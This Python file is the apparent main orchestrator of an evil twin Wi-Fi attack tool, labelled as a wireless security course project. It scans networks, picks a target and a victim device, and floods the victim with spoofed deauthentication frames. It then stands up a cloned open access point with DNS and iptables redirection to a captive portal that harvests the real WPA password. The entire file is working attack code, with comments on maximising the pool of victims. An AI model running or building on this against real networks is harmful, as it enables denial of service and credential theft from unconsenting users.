"""
scanner.py — Top-level orchestrators and CLI entry point.

Three orchestrators:
  - Scanner       : Phase 1+2 — discover networks, pick a target
  - VictimFinder  : Phase 3   — discover clients on the target, pick a victim
  - EvilTwin      : Phase 4   — operate the rogue AP (composes hostapd+dnsmasq)

Scanner and VictimFinder share a Template Method base (Discoverer) that owns
the generic "scan -> show -> pick or rescan" loop. EvilTwin is structurally
different (long-running daemon) so it doesn't subclass Discoverer.

All user-facing output goes through ui.py; logging is split (DEBUG to file,
INFO to stdout via a clean `[*]` prefix).
"""

import logging
import sys
import threading
import time
from abc import ABC, abstractmethod
from typing import Optional, Tuple

from scapy.all import Dot11, Dot11Beacon, Dot11ProbeReq, sniff

import ui
from attack import Deauthenticator
from captive_portal import CaptivePortal
from client import Client, ClientFrameParser, ClientRegistry
from network import BeaconParser, Network, NetworkRegistry
from services import DnsmasqService, HostapdService, TrafficRedirect
from setup import ChannelHopper, InterfaceManager

LOG_FILE = "scanner.log"
log = logging.getLogger("scanner")


# ---------------------------------------------------------------------------
# Template Method base — shared scan-display-select-rescan loop
# ---------------------------------------------------------------------------


class Discoverer(ABC):
    """Generic "run a scan, show results, let the user pick or rescan" loop.

    Concrete subclasses provide:
      - item_name      : what we're picking (used in prompts)
      - _run_scan()    : one scan pass; returns a list of items
      - _display()     : print the result table
      - _format_item() : one-line summary for the confirmation prompt
      - _empty_hint()  : (optional) extra advice shown when results are empty
    """

    item_name: str = "item"

    @abstractmethod
    def _run_scan(self) -> list:
        """Run one scan pass and return the discovered items (sorted)."""

    @abstractmethod
    def _display(self, items: list) -> None:
        """Render the result table to the user."""

    @abstractmethod
    def _format_item(self, item) -> str:
        """One-line summary of a selected item — shown for confirmation."""

    def _empty_hint(self) -> None:
        """Hook: print suggestions when a scan returned nothing."""

    def discover(self):
        """Public entry. Scans + selects, looping on rescan, returns chosen item."""
        while True:
            items = self._run_scan()
            self._display(items)

            if not items:
                self._empty_hint()
                try:
                    choice = input("\n  [r] rescan, [q] quit > ").strip().lower()
                except (KeyboardInterrupt, EOFError):
                    print()
                    sys.exit(0)
                if choice == "r":
                    continue
                sys.exit(0)

            action, selected = ui.select_with_rescan(
                items, self.item_name, self._format_item,
            )
            if action == "rescan":
                continue
            return selected


# ---------------------------------------------------------------------------
# Phase 1+2 — Network discovery and target selection
# ---------------------------------------------------------------------------


class Scanner(Discoverer):
    """Discovers APs by sniffing beacons while hopping channels."""

    SCAN_DURATION_SEC = 60
    item_name = "target"

    def __init__(
        self,
        interface_mgr: InterfaceManager,
        registry: Optional[NetworkRegistry] = None,
        parser_cls=BeaconParser,
        scan_duration_sec: Optional[int] = None,
    ):
        self.interface_mgr = interface_mgr
        self.registry = registry or NetworkRegistry()
        self.parser_cls = parser_cls
        self.scan_duration_sec = scan_duration_sec or self.SCAN_DURATION_SEC

        self._stats = {"total": 0, "beacons": 0, "parse_errors": 0}
        self._stats_lock = threading.Lock()

    def _handle_packet(self, pkt) -> None:
        with self._stats_lock:
            self._stats["total"] += 1
        if not pkt.haslayer(Dot11Beacon):
            return
        with self._stats_lock:
            self._stats["beacons"] += 1

        network = self.parser_cls.parse(pkt)
        if network is None:
            with self._stats_lock:
                self._stats["parse_errors"] += 1
            return

        is_new = self.registry.add_or_update(network)
        if is_new:
            log.debug(
                f"new network: {network.ssid} ({network.bssid}) "
                f"ch={network.channel} rssi={network.rssi} sec={network.security}"
            )

    def _reset_state(self) -> None:
        self.registry.clear()
        with self._stats_lock:
            self._stats = {"total": 0, "beacons": 0, "parse_errors": 0}

    def _run_scan(self) -> list:
        self._reset_state()

        ui.header(f"Phase 1 · Network Discovery  ({self.scan_duration_sec}s)")
        ui.note(
            f"Hopping channels 1-13 on {self.interface_mgr.interface}, "
            f"sniffing for beacons..."
        )

        with ChannelHopper(self.interface_mgr.interface):
            sniff(
                iface=self.interface_mgr.interface,
                prn=self._handle_packet,
                lfilter=lambda p: p.haslayer(Dot11Beacon),
                timeout=self.scan_duration_sec,
                store=False,
            )

        with self._stats_lock:
            log.debug(f"stats: {self._stats}")
        return self.registry.all_sorted()

    def _display(self, networks: list) -> None:
        ui.header("Phase 2 · Target Selection")
        if not networks:
            ui.warn("No networks discovered.")
            return

        open_count = sum(1 for n in networks if n.security == "Open")
        hidden_count = sum(1 for n in networks if n.ssid == "<Hidden>")
        ui.note(
            f"{len(networks)} networks  |  "
            f"{open_count} open  |  {hidden_count} hidden  "
            f"(sorted by signal strength)"
        )
        print()

        rows = []
        for i, n in enumerate(networks):
            rssi = f"{n.rssi}" if n.rssi is not None else "—"
            rows.append([i, n.ssid, n.bssid, n.channel, rssi, n.security])
        ui.print_table(
            headers=["#", "SSID", "BSSID", "CH", "RSSI", "Security"],
            widths=[3, 28, 17, 3, 4, 8],
            rows=rows,
        )

    def _format_item(self, target: Network) -> str:
        return f"{target.ssid}  ch={target.channel}  {target.security}  ({target.bssid})"

    def _empty_hint(self) -> None:
        ui.hint("Verify the adapter actually supports monitor mode.")
        ui.hint("Try: sudo tcpdump -i <iface> -c 5  (should show 802.11 frames)")


# ---------------------------------------------------------------------------
# Phase 3 — Victim identification on the chosen target
# ---------------------------------------------------------------------------


class VictimFinder(Discoverer):
    """Discovers active clients of a target AP by sniffing on its channel.

    Once we know the target's BSSID and channel, we stop hopping and dwell on
    that channel so we capture every frame the AP exchanges with its clients.
    """

    SCAN_DURATION_SEC = 30
    item_name = "victim"

    def __init__(
        self,
        interface_mgr: InterfaceManager,
        target: Network,
        registry: Optional[ClientRegistry] = None,
        parser_cls=ClientFrameParser,
        scan_duration_sec: Optional[int] = None,
    ):
        self.interface_mgr = interface_mgr
        self.target = target
        self.registry = registry or ClientRegistry()
        self.parser_cls = parser_cls
        self.scan_duration_sec = scan_duration_sec or self.SCAN_DURATION_SEC
        self.target_bssid = target.bssid.lower()

        self._stats = {
            "total": 0,
            "management_frames": 0,
            "control_frames": 0,
            "data_frames": 0,
            "target_addr_hits": 0,
            "target_beacons": 0,
            "target_client_frames": 0,
            "target_data_frames": 0,
            "ignored_target_ap_frames": 0,
            "probe_requests": 0,
            "candidates": 0,
            "matched": 0,
            "target_matches": 0,
            "probe_matches": 0,
            "target_rejected": 0,
            "probe_rejected": 0,
            "rejected_candidates": 0,
        }
        self._stats_lock = threading.Lock()
        self._debug_frames_printed = 0
        self._debug_target_rejects_printed = 0
        self._debug_probe_rejects_printed = 0
        self._debug_matches_printed = 0
        self._debug_ignored_printed = 0
        self._debug_frame_limit = 12
        self._debug_target_reject_limit = 20
        self._debug_probe_reject_limit = 10
        self._debug_match_limit = 20
        self._debug_ignored_limit = 8

    def _bump_stat(self, key: str) -> int:
        with self._stats_lock:
            self._stats[key] += 1
            return self._stats[key]

    @staticmethod
    def _normal_addr(mac: Optional[str]) -> Optional[str]:
        return mac.lower() if isinstance(mac, str) else mac

    def _frame_addresses(self, pkt) -> tuple:
        dot11 = pkt[Dot11]
        return (
            self._normal_addr(getattr(dot11, "addr1", None)),
            self._normal_addr(getattr(dot11, "addr2", None)),
            self._normal_addr(getattr(dot11, "addr3", None)),
        )

    def _frame_summary(self, pkt, a1: str, a2: str, a3: str) -> str:
        dot11 = pkt[Dot11]
        rssi = getattr(pkt, "dBm_AntSignal", None)
        rssi_text = f"{rssi}dBm" if rssi is not None else "rssi=?"
        frame_type, subtype = self._type_subtype(pkt)
        return (
            f"{self._frame_name(frame_type, subtype)} "
            f"type={frame_type if frame_type is not None else '?'} "
            f"subtype={subtype if subtype is not None else '?'} "
            f"a1={a1 or '-'} a2={a2 or '-'} a3={a3 or '-'} {rssi_text}"
        )

    @staticmethod
    def _type_subtype(pkt) -> tuple:
        dot11 = pkt[Dot11]
        return getattr(dot11, "type", None), getattr(dot11, "subtype", None)

    @staticmethod
    def _frame_name(frame_type, subtype) -> str:
        management = {
            0: "assoc-req",
            1: "assoc-resp",
            2: "reassoc-req",
            3: "reassoc-resp",
            4: "probe-req",
            5: "probe-resp",
            8: "beacon",
            10: "disassoc",
            11: "auth",
            12: "deauth",
            13: "action",
        }
        control = {
            8: "block-ack-req",
            9: "block-ack",
            10: "ps-poll",
            11: "rts",
            12: "cts",
            13: "ack",
        }
        if frame_type == 0:
            return management.get(subtype, "mgmt")
        if frame_type == 1:
            return control.get(subtype, "control")
        if frame_type == 2:
            return "data"
        return "unknown"

    @staticmethod
    def _target_frame_can_identify_client(frame_type, subtype) -> bool:
        # Data frames usually expose STA<->AP traffic directly. A small set of
        # management frames can also expose a station MAC; beacons/probe
        # responses do not, because they are AP-only broadcasts. Some control
        # frames with two address fields can expose client MACs too.
        if frame_type == 2:
            return True
        if frame_type == 1:
            return subtype in (8, 9, 10, 11)
        return frame_type == 0 and subtype in (0, 2, 10, 11, 12, 13)

    def _probe_ssid_for_debug(self, pkt) -> str:
        probe_reader = getattr(self.parser_cls, "probe_ssid", None)
        if probe_reader is None:
            return "<unavailable>"
        probe_ssid = probe_reader(pkt)
        if probe_ssid is None:
            return "<missing>"
        if probe_ssid == "":
            return "<wildcard>"
        return probe_ssid

    def _print_scan_summary(self, stats: dict) -> None:
        ui.note(
            "DEBUG summary: "
            f"802.11 frames={stats['total']}  "
            f"mgmt/control/data={stats['management_frames']}/"
            f"{stats['control_frames']}/{stats['data_frames']}  "
            f"target-address frames={stats['target_addr_hits']}  "
            f"target beacons={stats['target_beacons']}  "
            f"client-candidate frames={stats['target_client_frames']}  "
            f"target data={stats['target_data_frames']}  "
            f"probe requests={stats['probe_requests']}  "
            f"candidates parsed={stats['candidates']}  "
            f"matches={stats['matched']} "
            f"(target={stats['target_matches']}, probe={stats['probe_matches']})  "
            f"rejected={stats['rejected_candidates']} "
            f"(target={stats['target_rejected']}, probe={stats['probe_rejected']})"
        )
        if stats["total"] == 0:
            ui.warn("DEBUG: no 802.11 frames were captured at all.")
            ui.hint("This usually means monitor mode failed, the interface name is wrong, or the radio is deaf.")
        elif stats["data_frames"] > 0 and stats["target_data_frames"] == 0:
            ui.warn("DEBUG: data frames exist in the air, but none are from/to the selected BSSID.")
            ui.hint("The connected devices may be on another BSSID/radio with the same SSID.")
            ui.hint("In Phase 2, check for another row named the same SSID but a different BSSID/channel.")
        elif stats["target_beacons"] > 0 and stats["target_client_frames"] == 0:
            ui.warn("DEBUG: target AP beacons were heard, but no client traffic for that AP was heard.")
            ui.hint("The channel is probably correct. The AP may have no active clients, or clients are idle.")
            ui.hint("Generate traffic from a device on that Wi-Fi, or scan longer.")
        elif stats["data_frames"] == 0 and stats["target_beacons"] > 0:
            ui.warn("DEBUG: no data frames were captured at all during this scan.")
            ui.hint("The channel is right, but clients may be idle or this adapter/driver is only showing management traffic.")
            ui.hint("Start traffic from a connected phone/laptop, then rescan Phase 3.")
        elif stats["target_addr_hits"] == 0 and stats["probe_requests"] == 0:
            ui.warn("DEBUG: the adapter hears Wi-Fi, but nothing related to the target was seen.")
            ui.hint("Most likely wrong channel, quiet AP, or the target beacon advertised a stale channel.")
        elif stats["target_addr_hits"] == 0:
            ui.warn("DEBUG: probe requests were seen, but no frames carried the target BSSID.")
            ui.hint("If no probe matched the SSID, wait longer or pick a busier network.")
        elif stats["matched"] == 0:
            ui.warn("DEBUG: target/probe candidate frames were seen, but no valid unicast client MAC was accepted.")
            ui.hint("Check DEBUG target candidate rejected lines for addr1/addr2/addr3 patterns.")
            ui.hint("Probe rejects are normal unless probe_ssid equals the target SSID.")

    def _handle_packet(self, pkt) -> None:
        packet_no = self._bump_stat("total")
        a1, a2, a3 = self._frame_addresses(pkt)
        target_hit = self.target_bssid in (a1, a2, a3)
        is_probe = bool(pkt.haslayer(Dot11ProbeReq))
        frame_type, subtype = self._type_subtype(pkt)
        is_target_beacon = target_hit and frame_type == 0 and subtype == 8
        is_target_client_frame = (
            target_hit and self._target_frame_can_identify_client(frame_type, subtype)
        )

        if frame_type == 0:
            self._bump_stat("management_frames")
        elif frame_type == 1:
            self._bump_stat("control_frames")
        elif frame_type == 2:
            self._bump_stat("data_frames")
        if target_hit:
            self._bump_stat("target_addr_hits")
        if is_target_beacon:
            self._bump_stat("target_beacons")
        if is_target_client_frame:
            self._bump_stat("target_client_frames")
        if target_hit and frame_type == 2:
            self._bump_stat("target_data_frames")
        if is_probe:
            self._bump_stat("probe_requests")

        if self._debug_frames_printed < self._debug_frame_limit:
            self._debug_frames_printed += 1
            ui.note(
                f"DEBUG frame {packet_no}: {self._frame_summary(pkt, a1, a2, a3)} "
                f"target_hit={target_hit} probe_req={is_probe}"
            )

        if not is_target_client_frame and not is_probe:
            if target_hit:
                self._bump_stat("ignored_target_ap_frames")
                if self._debug_ignored_printed < self._debug_ignored_limit:
                    self._debug_ignored_printed += 1
                    reason = "beacon" if is_target_beacon else "AP-only/non-client frame"
                    ui.note(
                        f"DEBUG target frame ignored ({reason}): "
                        f"{self._frame_summary(pkt, a1, a2, a3)}"
                    )
            return

        self._bump_stat("candidates")

        client_mac = None
        source = None
        if is_target_client_frame:
            client_mac = self.parser_cls.extract_client(pkt, self.target_bssid)
            source = "target-frame"

        # Fallback: phones probe for saved SSIDs even when not associated.
        # Catching probes widens our victim pool to "anyone who has saved
        # this network" — exactly the people who'll auto-join our twin.
        if client_mac is None and is_probe:
            client_mac = self.parser_cls.extract_probing_client(pkt, self.target.ssid)
            source = "probe"

        if client_mac is None:
            self._bump_stat("rejected_candidates")
            if is_target_client_frame:
                self._bump_stat("target_rejected")
                if self._debug_target_rejects_printed < self._debug_target_reject_limit:
                    self._debug_target_rejects_printed += 1
                    ui.note(
                        "DEBUG target candidate rejected: "
                        f"{self._frame_summary(pkt, a1, a2, a3)}"
                    )
            elif is_probe:
                self._bump_stat("probe_rejected")
                if self._debug_probe_rejects_printed < self._debug_probe_reject_limit:
                    self._debug_probe_rejects_printed += 1
                    ui.note(
                        "DEBUG probe rejected: "
                        f"probe_ssid={self._probe_ssid_for_debug(pkt)!r} "
                        f"target_ssid={self.target.ssid!r} "
                        f"client={a2 or '-'} {self._frame_summary(pkt, a1, a2, a3)}"
                    )
            return

        self._bump_stat("matched")
        if source == "probe":
            self._bump_stat("probe_matches")
        else:
            self._bump_stat("target_matches")

        rssi = getattr(pkt, "dBm_AntSignal", None)
        is_new = self.registry.observe(client_mac, self.target.bssid, rssi)
        if is_new or self._debug_matches_printed < self._debug_match_limit:
            self._debug_matches_printed += 1
            ui.note(
                f"DEBUG match ({source}): client={client_mac} "
                f"rssi={rssi if rssi is not None else '?'} "
                f"{self._frame_summary(pkt, a1, a2, a3)}"
            )
        if is_new:
            log.debug(
                f"new client ({source}): {client_mac} on "
                f"{self.target.ssid} ({self.target.bssid})"
            )

    def _reset_state(self) -> None:
        self.registry.clear()
        with self._stats_lock:
            self._stats = {
                "total": 0,
                "management_frames": 0,
                "control_frames": 0,
                "data_frames": 0,
                "target_addr_hits": 0,
                "target_beacons": 0,
                "target_client_frames": 0,
                "target_data_frames": 0,
                "ignored_target_ap_frames": 0,
                "probe_requests": 0,
                "candidates": 0,
                "matched": 0,
                "target_matches": 0,
                "probe_matches": 0,
                "target_rejected": 0,
                "probe_rejected": 0,
                "rejected_candidates": 0,
            }
        self._debug_frames_printed = 0
        self._debug_target_rejects_printed = 0
        self._debug_probe_rejects_printed = 0
        self._debug_matches_printed = 0
        self._debug_ignored_printed = 0

    def _lock_to_target_channel(self) -> bool:
        if self.target.channel == "?":
            ui.warn("Target beacon had no channel — staying on current channel.")
            return False
        ok = self.interface_mgr.set_channel(self.target.channel)
        ui.note(f"DEBUG: set_channel({self.target.channel}) returned {ok}")
        if not ok:
            ui.warn(f"Failed to lock channel {self.target.channel} — continuing anyway.")
        return ok

    def _run_scan(self) -> list:
        self._reset_state()

        ui.header(f"Phase 3 · Victim Identification  ({self.scan_duration_sec}s)")
        ui.note(
            f"Target: {self.target.ssid}  ({self.target.bssid})  "
            f"ch={self.target.channel}"
        )
        self._lock_to_target_channel()
        ui.note("Sniffing all 802.11 frames, then filtering target/probe candidates in Python...")
        ui.note(
            "DEBUG: target beacons prove the channel is right; "
            "client-candidate frames prove clients are talking."
        )

        sniff(
            iface=self.interface_mgr.interface,
            prn=self._handle_packet,
            lfilter=lambda p: p.haslayer(Dot11),
            timeout=self.scan_duration_sec,
            store=False,
        )

        with self._stats_lock:
            stats = dict(self._stats)
            log.debug(f"stats: {stats}")
        self._print_scan_summary(stats)
        return self.registry.all_sorted()

    def _display(self, clients: list) -> None:
        if not clients:
            ui.warn(
                f"No active clients found on {self.target.ssid} in "
                f"{self.scan_duration_sec}s."
            )
            return

        ui.note(f"{len(clients)} client(s) seen (sorted by activity).")
        print()
        now = time.time()
        rows = []
        for i, c in enumerate(clients):
            rssi = f"{c.rssi}" if c.rssi is not None else "—"
            ago = int(now - c.last_seen)
            rows.append([i, c.mac, c.packets, rssi, f"{ago}s ago"])
        ui.print_table(
            headers=["#", "MAC", "Packets", "RSSI", "Last seen"],
            widths=[3, 17, 7, 4, 10],
            rows=rows,
        )

    def _format_item(self, victim: Client) -> str:
        rssi = f"{victim.rssi} dBm" if victim.rssi is not None else "?"
        return f"{victim.mac}  packets={victim.packets}  rssi={rssi}"

    def _empty_hint(self) -> None:
        ui.hint("The target may simply have no clients using it right now.")
        ui.hint("Pick a busier network from Phase 2, or rescan.")


# ---------------------------------------------------------------------------
# Phase 4 — Evil Twin: operate a rogue AP cloning the target network
# ---------------------------------------------------------------------------


class EvilTwin:
    """Composes HostapdService + DnsmasqService to run the rogue AP.

    The twin is Open (no PSK) — Phase 6 will demand the original WPA password
    via the captive portal. Cloning WPA2 cryptographically isn't possible
    without the key, and isn't necessary: users see "their" SSID and connect.
    """

    def __init__(
        self,
        interface_mgr: InterfaceManager,
        target: Network,
        victim: Optional[Client] = None,
    ):
        self.interface_mgr = interface_mgr
        self.target = target
        self.victim = victim  # used to flag when our chosen victim connects

        self._connected: dict = {}
        self._connected_lock = threading.Lock()

        self.hostapd = HostapdService(
            interface=interface_mgr.interface,
            ssid=target.ssid,
            channel=target.channel,
            on_client_event=self._on_client_event,
        )
        self.dnsmasq = DnsmasqService(interface=interface_mgr.interface)
        # Iptables rules that DNAT port-80 to us and kill port-443 so any
        # client browser — even one using DoH/Private DNS — ends up at the
        # captive portal instead of getting "no internet" from a black hole.
        self.traffic = TrafficRedirect(
            interface=interface_mgr.interface,
            gateway_ip=self.dnsmasq.AP_IP,
        )

    def _on_client_event(self, event: str, mac: str) -> None:
        with self._connected_lock:
            if event == "connected":
                self._connected[mac] = time.time()
                is_victim = (
                    self.victim is not None
                    and mac.lower() == self.victim.mac.lower()
                )
                tag = "  *** VICTIM ***" if is_victim else ""
                ui.success(f"client joined evil twin: {mac}{tag}")
            elif event == "disconnected":
                self._connected.pop(mac, None)
                ui.note(f"client left evil twin: {mac}")

    @property
    def connected_clients(self) -> list:
        with self._connected_lock:
            return list(self._connected.keys())

    def start(self) -> bool:
        if self.target.channel == "?":
            log.error("Cannot start evil twin: target channel unknown.")
            return False

        if not self.interface_mgr.prepare_for_ap_mode():
            log.error("Could not prepare interface for AP mode.")
            return False

        if not self.hostapd.start():
            log.error("hostapd failed to start — evil twin aborted.")
            return False

        if not self.dnsmasq.start():
            log.error("dnsmasq failed to start — tearing down hostapd.")
            self.hostapd.stop()
            return False

        # iptables redirect goes in LAST so dnsmasq/hostapd own the iface IP
        # first. Failure here isn't fatal — the portal still works for clients
        # that respect our DNS hijack; we just lose the DoH-bypass safety net.
        self.traffic.start()

        ui.header("Evil Twin · LIVE")
        ui.note(f"SSID    : {self.target.ssid}")
        ui.note(f"Channel : {self.target.channel}")
        ui.note(f"AP IP   : {self.dnsmasq.AP_IP}")
        if self.victim:
            ui.note(f"Victim  : {self.victim.mac}")
        return True

    def stop(self) -> None:
        # Reverse order: iptables first (added last), then dnsmasq, then hostapd.
        # Each one wraps stop() so a failure in one doesn't leak the next.
        self.traffic.stop()
        self.dnsmasq.stop()
        self.hostapd.stop()

    def __enter__(self) -> "EvilTwin":
        if not self.start():
            raise RuntimeError("Failed to start Evil Twin")
        return self

    def __exit__(self, exc_type, exc_val, exc_tb) -> None:
        self.stop()


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------


def _banner() -> None:
    print()
    print("  ╔══════════════════════════════════════════════╗")
    print("  ║          Evil Twin Attack Tool               ║")
    print("  ║       Wireless and Mobile Network Security   ║")
    print("  ╚══════════════════════════════════════════════╝")


def main() -> None:
    ui.configure_logging(LOG_FILE, logger_name="scanner")
    _banner()
    InterfaceManager.check_root()

    if len(sys.argv) >= 2:
        iface_mgr = InterfaceManager(sys.argv[1])
    else:
        iface_mgr = InterfaceManager.from_user_selection()

    ui.header("Interface Setup")
    ui.note(f"Interface : {iface_mgr.interface}")
    if not iface_mgr.set_monitor_mode():
        ui.warn("Could not put the adapter into monitor mode. Aborting.")
        sys.exit(1)
    ui.success("Monitor mode active.")

    try:
        # ---- Phase 1 + 2: Network Discovery & Target Selection
        target = Scanner(iface_mgr).discover()
        ui.success(
            f"Target locked: {target.ssid} ({target.bssid}) "
            f"ch {target.channel}"
        )

        # ---- Phase 3: Victim Identification
        victim = VictimFinder(iface_mgr, target).discover()
        ui.success(f"Victim locked: {victim.mac}")

        # ---- Phase 5: Targeted Disconnection (continuous, single-adapter)
        # Deauth and AP mode are mutually exclusive on one adapter, so we run
        # deauth as long as we possibly can — from now until the user actually
        # commits to launching the twin. The context manager guarantees the
        # thread stops before we touch the interface mode, even on Ctrl-C.
        ui.header("Phase 5 · Continuous Deauth")
        with Deauthenticator(iface_mgr, target, victim):
            ui.note(
                f"Spoofing deauth from {target.bssid} to {victim.mac} every "
                f"~100ms. The victim should be unable to stay on '{target.ssid}'."
            )
            if not ui.confirm(f"Launch Evil Twin '{target.ssid}' now?"):
                ui.note("Skipped Evil Twin — exiting.")
                return
        # Deauth stopped here. The interface is still in monitor mode; EvilTwin
        # will flip it to AP mode in the next step.

        # ---- Phase 4: Evil Twin
        try:
            with EvilTwin(iface_mgr, target, victim) as twin, \
                 CaptivePortal(ssid=target.ssid) as portal:
                # ---- Phase 6: Captive Portal lives in CaptivePortal's daemon
                # thread. Block here until creds arrive or the user Ctrl-Cs.
                ui.note("Captive portal listening on port 80.")
                ui.note("Waiting for victim to submit credentials — Ctrl-C to stop.")
                try:
                    while not portal.captured:
                        time.sleep(1)
                    ui.header("Phase 6 · Credentials Captured")
                    ui.success("Attack complete.")
                except KeyboardInterrupt:
                    print()
                    ui.note("Stopped by user.")
        except RuntimeError as e:
            # EvilTwin / CaptivePortal __enter__ raised — already logged the
            # specific cause above. Exit cleanly, no traceback.
            log.error(f"Phase 4/6 failed: {e}")
    finally:
        ui.header("Cleanup")
        iface_mgr.set_managed_mode()
        ui.note("Interface restored. Bye.")


if __name__ == "__main__":
    main()
